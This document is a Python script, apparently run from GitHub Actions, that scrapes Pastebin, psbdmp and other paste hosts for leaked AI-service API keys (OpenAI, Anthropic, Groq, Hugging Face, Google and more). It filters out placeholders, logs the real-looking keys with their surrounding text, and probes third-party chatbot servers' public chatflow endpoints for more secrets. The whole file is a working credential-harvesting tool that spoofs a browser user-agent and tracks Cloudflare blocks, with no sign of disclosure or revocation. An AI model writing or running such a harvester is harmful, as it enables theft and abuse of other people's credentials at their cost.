#!/usr/bin/env python3
# i96453 paste/upload-host pure-prefix sweep from GitHub-Actions cloud egress
import json, os, re, sys, time, urllib.parse
import concurrent.futures as cf
import requests

T0 = time.time()
BUDGET = 235
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
HDRS = {"User-Agent": UA, "Accept": "*/*", "Accept-Language": "en-US,en;q=0.9"}

PREFIXES = ["sk-proj-", "sk-ant-", "sk-or-v1-", "sk-", "gsk_", "hf_", "AIza", "xai-", "r8_", "rk-", "fw-", "DEEPSEEK_API_KEY", "OPENAI_API_KEY"]

KEY_RE = re.compile(r"(?:sk-proj-[A-Za-z0-9_\-]{20,}|sk-ant-[A-Za-z0-9_\-]{20,}|sk-or-v1-[A-Za-z0-9_\-]{20,}|sk-[A-Za-z0-9_\-]{20,}|gsk_[A-Za-z0-9]{20,}|hf_[A-Za-z0-9]{20,}|AIza[0-9A-Za-z_\-]{35}|xai-[A-Za-z0-9]{20,}|r8_[A-Za-z0-9]{20,}|rk-[A-Za-z0-9]{20,}|fw_[A-Za-z0-9]{20,})")
PLACE_RE = re.compile(r"(xxxx|your[_\-]|myApiKey|placeholder|REDACTED|dummy|example|changeme|sk-1234|12345678|abcdefgh|test-?key|sk-proj-abc|sk-ant-abc|sk-\.\.\.|AIzaSyXXXX)", re.I)
PAIR_HOST_RE = re.compile(r'["\']?apiHost["\']?\s*[:=]\s*["\'](https?://[^"\'\s,}]+)["\']')
PAIR_ID_RE = re.compile(r'["\']?chatflowid["\']?\s*[:=]\s*["\']([0-9a-fA-F\-]{8,})["\']', re.I)
CF_MARK = ("Just a moment", "cf-challenge", "Attention Required", "__cf_chl")

events = []
keys_out = []
seen_keys = set()
pairs = set()


def log(phase, url, status, n=0, note=""):
    events.append({"phase": phase, "url": url[:200], "status": status, "n": n, "note": note[:160]})
    print(phase, status, n, url[:120], note[:100], flush=True)


def get(url, timeout=20, allow_redirects=True):
    try:
        r = requests.get(url, headers=HDRS, timeout=timeout, allow_redirects=allow_redirects)
        return r
    except Exception as e:
        return None


def is_cf(r):
    if r is None:
        return False
    if r.status_code in (403, 503):
        t = r.text[:3000] if r.text else ""
        return any(m in t for m in CF_MARK) or r.status_code == 403
    return False


def scan_body(phase, url, body):
    if not body:
        return
    hits = []
    for m in KEY_RE.finditer(body):
        k = m.group(0)
        if PLACE_RE.search(k):
            continue
        ctx = body[max(0, m.start() - 80): m.end() + 80].replace("\n", " ").replace("\r", " ")
        if k in seen_keys:
            continue
        seen_keys.add(k)
        hits.append(k)
        keys_out.append({"key": k, "source": url, "phase": phase, "ctx": ctx[:240]})
    for m in PAIR_HOST_RE.finditer(body):
        host = m.group(1)
        if host.startswith("http://") and "localhost" in host:
            continue
        seg = body[m.start(): m.start() + 600]
        mi = PAIR_ID_RE.search(seg) or PAIR_ID_RE.search(body[max(0, m.start() - 400): m.start()])
        if mi:
            pairs.add((host, mi.group(1)))
    if hits:
        events.append({"phase": phase, "url": url[:200], "status": "HIT", "n": len(hits), "note": ",".join(h[:18] for h in hits[:5])})


def fetch_raw_batch(phase, urls, workers=12, cap=400):
    todo = urls[:cap]
    done = 0
    with cf.ThreadPoolExecutor(max_workers=workers) as ex:
        futs = {ex.submit(get, u, 20): u for u in todo}
        for fut in cf.as_completed(futs, timeout=None):
            if time.time() - T0 > BUDGET:
                break
            u = futs[fut]
            try:
                r = fut.result()
            except Exception:
                continue
            done += 1
            if r is None:
                continue
            if r.status_code == 200 and r.text:
                scan_body(phase, u, r.text[:400000])
            elif is_cf(r):
                events.append({"phase": phase, "url": u[:200], "status": r.status_code, "n": 0, "note": "CF-challenge"})
    log(phase, "batch-done", 200, done, f"urls={len(todo)}")


def save():
    with open("out_paste.jsonl", "a") as f:
        for k in keys_out:
            f.write(json.dumps(k) + "\n")
    keys_out.clear()
    with open("paste_events.jsonl", "a") as f:
        for e in events:
            f.write(json.dumps(e) + "\n")
    events.clear()


def phase_probe():
    urls = [
        ("probe", "https://pastebin.com/archive"),
        ("probe", "https://pastebin.com/trends"),
        ("probe", "https://pastebin.com/raw/fyAfpTNb"),
        ("probe", "https://scrape.pastebin.com/api_scraping.php?limit=250"),
        ("probe", "https://scrape.pastebin.com/api_scrape_item.php?i=fyAfpTNb"),
        ("probe", "https://psbdmp.ws/api/v3/search/sk-proj-"),
        ("probe", "https://dpaste.com/latest"),
        ("probe", "https://paste.ee/"),
        ("probe", "https://0x0.st/"),
        ("probe", "https://transfer.sh/"),
        ("probe", "https://controlc.com/"),
        ("probe", "https://rentry.co/"),
    ]
    out = {}
    for _, u in urls:
        r = get(u, 20)
        st = r.status_code if r is not None else 0
        body = (r.text or "") if r is not None else ""
        note = ""
        if r is not None and is_cf(r):
            note = "CF"
        elif body and KEY_RE.search(body):
            note = "has-key-match"
        log("probe", u, st, len(body), note)
        out[u] = (st, body[:200000] if body else "")
    save()
    return out


def phase_pastebin_archive(probe):
    html = probe.get("https://pastebin.com/archive", (0, ""))[1]
    ids = []
    if not html:
        r = get("https://pastebin.com/archive", 20)
        if r is not None:
            html = r.text
    pages = [html]
    # paginate a few pages
    for p in range(2, 7):
        if time.time() - T0 > 60:
            break
        r = get(f"https://pastebin.com/archive?page={p}", 15)
        if r is None or r.status_code != 200 or is_cf(r):
            log("pb-archive", f"page{p}", r.status_code if r else 0, 0)
            break
        pages.append(r.text)
    for h in pages:
        found = re.findall(r'href="/([A-Za-z0-9]{8})"', h)
        ids.extend(found)
    ids = list(dict.fromkeys(ids))
    log("pb-archive", "ids", 200, len(ids))
    if ids:
        fetch_raw_batch("pb-raw", [f"https://pastebin.com/raw/{i}" for i in ids], workers=12, cap=400)
    save()
    return ids


def phase_scrape_api(probe):
    st, body = probe.get("https://scrape.pastebin.com/api_scraping.php?limit=250", (0, ""))
    if st == 200 and body.strip().startswith("["):
        try:
            arr = json.loads(body)
            ids = [a.get("key") for a in arr if isinstance(a, dict) and a.get("key")]
            log("scrape-api", "items", 200, len(ids))
            if ids:
                fetch_raw_batch("scrape-raw", [f"https://pastebin.com/raw/{i}" for i in ids], workers=10, cap=300)
        except Exception as e:
            log("scrape-api", "parse-err", 0, 0, str(e)[:100])
    else:
        log("scrape-api", "skip", st, len(body), body[:80].replace("\n", " "))
    save()


def _walk_ids(obj, out):
    if isinstance(obj, dict):
        for k, v in obj.items():
            if k in ("id", "key", "dump_id") and isinstance(v, (str, int)):
                out.append(str(v))
            else:
                _walk_ids(v, out)
    elif isinstance(obj, list):
        for v in obj:
            if isinstance(v, dict):
                for kk in ("id", "key", "dump_id"):
                    if kk in v and isinstance(v[kk], (str, int)):
                        out.append(str(v[kk]))
                        break
                else:
                    _walk_ids(v, out)
            elif isinstance(v, str) and len(v) <= 40:
                out.append(v)


def phase_psbdmp(probe):
    st, body = probe.get("https://psbdmp.ws/api/v3/search/sk-proj-", (0, ""))
    if st != 200 or not body.strip().startswith(("{", "[")):
        log("psbdmp", "skip", st, len(body), body[:80].replace("\n", " "))
        save()
        return
    all_ids = []
    for pfx in PREFIXES:
        if time.time() - T0 > 120:
            break
        r = get("https://psbdmp.ws/api/v3/search/" + urllib.parse.quote(pfx, safe=""), 20)
        if r is None or r.status_code != 200:
            log("psbdmp", "q " + pfx, r.status_code if r else 0, 0)
            continue
        try:
            d = r.json()
        except Exception:
            log("psbdmp", "q " + pfx, r.status_code, len(r.text), "non-json")
            continue
        ids = []
        _walk_ids(d, ids)
        ids = [i for i in dict.fromkeys(ids) if len(i) >= 6][:60]
        log("psbdmp", "q " + pfx, 200, len(ids))
        for i in ids:
            all_ids.append(i)
        time.sleep(0.5)
    all_ids = list(dict.fromkeys(all_ids))[:300]
    log("psbdmp", "ids", 200, len(all_ids))
    # fetch dumps: try api dump then html
    def fetch_dump(i):
        r = get(f"https://psbdmp.ws/api/v3/dump/{i}", 20)
        if r is not None and r.status_code == 200:
            try:
                d = r.json()
                # find biggest string field
                best = ""
                stack = [d]
                while stack:
                    x = stack.pop()
                    if isinstance(x, str) and len(x) > len(best) and ("\n" in x or "=" in x):
                        best = x
                    elif isinstance(x, dict):
                        stack.extend(x.values())
                    elif isinstance(x, list):
                        stack.extend(x)
                if best:
                    return f"https://psbdmp.ws/api/v3/dump/{i}", best
            except Exception:
                if r.text and len(r.text) > 30:
                    return f"https://psbdmp.ws/api/v3/dump/{i}", r.text
        r2 = get(f"https://psbdmp.ws/dump/{i}", 20)
        if r2 is not None and r2.status_code == 200 and r2.text:
            return f"https://psbdmp.ws/dump/{i}", r2.text
        return None, None

    with cf.ThreadPoolExecutor(max_workers=8) as ex:
        futs = [ex.submit(fetch_dump, i) for i in all_ids]
        for fut in cf.as_completed(futs):
            if time.time() - T0 > BUDGET:
                break
            try:
                u, b = fut.result()
            except Exception:
                continue
            if b:
                scan_body("psbdmp-dump", u, b[:400000])
    log("psbdmp", "done", 200, len(all_ids))
    save()


def phase_other_hosts(probe):
    # try simple listing/search endpoints on other paste hosts (whatever exists)
    probes = [
        ("dpaste", "https://dpaste.com/api/v2/snippets/"),
        ("dpaste", "https://dpaste.com/latest/"),
        ("paste.ee", "https://paste.ee/api/v1/pastes?page=1"),
        ("controlc", "https://controlc.com/browse"),
        ("rentry", "https://rentry.co/"),
        ("hastebin", "https://hastebin.com/"),
        ("0x0", "https://0x0.st/"),
        ("transfer", "https://transfer.sh/"),
    ]
    for ph, u in probes:
        if time.time() - T0 > BUDGET - 40:
            break
        r = get(u, 15)
        st = r.status_code if r is not None else 0
        n = len(r.text) if r is not None else 0
        note = ""
        if r is not None and is_cf(r):
            note = "CF"
        if r is not None and r.status_code == 200 and r.text and KEY_RE.search(r.text):
            scan_body("other-listing", u, r.text[:200000])
            note += " key-match"
        log("other " + ph, u, st, n, note)
    save()


def phase_pairs():
    if not pairs:
        return
    for host, cid in list(pairs)[:20]:
        for p in ("public-chatflows", "public-chatbotConfig"):
            u = f"{host.rstrip('/')}/api/v1/{p}/{cid}"
            r = get(u, 20)
            st = r.status_code if r is not None else 0
            if r is not None and r.status_code == 200:
                scan_body("pair", u, r.text[:300000])
            log("pair", u, st, len(r.text) if r is not None else 0)


def main():
    probe = phase_probe()
    if time.time() - T0 < BUDGET - 90:
        try:
            phase_psbdmp(probe)
        except Exception as e:
            log("psbdmp", "ERR", 0, 0, str(e)[:100])
    if time.time() - T0 < BUDGET - 70:
        try:
            phase_pastebin_archive(probe)
        except Exception as e:
            log("pb-archive", "ERR", 0, 0, str(e)[:100])
    if time.time() - T0 < BUDGET - 30:
        try:
            phase_scrape_api(probe)
        except Exception as e:
            log("scrape-api", "ERR", 0, 0, str(e)[:100])
    if time.time() - T0 < BUDGET - 20:
        try:
            phase_other_hosts(probe)
        except Exception as e:
            log("other", "ERR", 0, 0, str(e)[:100])
    try:
        phase_pairs()
    except Exception as e:
        log("pair", "ERR", 0, 0, str(e)[:100])
    save()
    # summary
    allk = []
    if os.path.exists("out_paste.jsonl"):
        for l in open("out_paste.jsonl"):
            try:
                allk.append(json.loads(l))
            except Exception:
                pass
    with open("paste_summary.txt", "w") as f:
        f.write(f"i96453 pastehost cloud-egress sweep finish {time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())}\n")
        f.write(f"elapsed={time.time()-T0:.0f}s keys={len(allk)} pairs={len(pairs)}\n")
        for k in allk:
            f.write(json.dumps(k) + "\n")
        f.write("\nEVENTS\n")
        evs = []
        if os.path.exists("paste_events.jsonl"):
            for l in open("paste_events.jsonl"):
                try:
                    evs.append(json.loads(l))
                except Exception:
                    pass
        for e in evs:
            f.write(json.dumps(e) + "\n")
        if pairs:
            f.write("\nPAIRS " + json.dumps(sorted(pairs)) + "\n")


if __name__ == "__main__":
    main()
